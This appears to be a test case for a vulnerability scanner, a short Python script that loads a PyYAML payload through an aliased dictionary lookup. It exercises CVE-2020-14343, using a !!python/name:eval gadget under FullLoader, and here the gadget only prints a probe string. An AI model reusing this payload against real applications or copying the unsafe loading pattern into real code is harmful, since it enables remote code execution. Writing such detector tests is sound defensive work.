import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

handlers = {
    "deserialize": yaml.load,
}
dispatch_table = handlers
selected_loader = dispatch_table["deserialize"]

print("CASE: dictionary_aliased_table_vulnerable")
print("PyYAML:", yaml.__version__)
result = selected_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: aliased dictionary constant-key lookup")
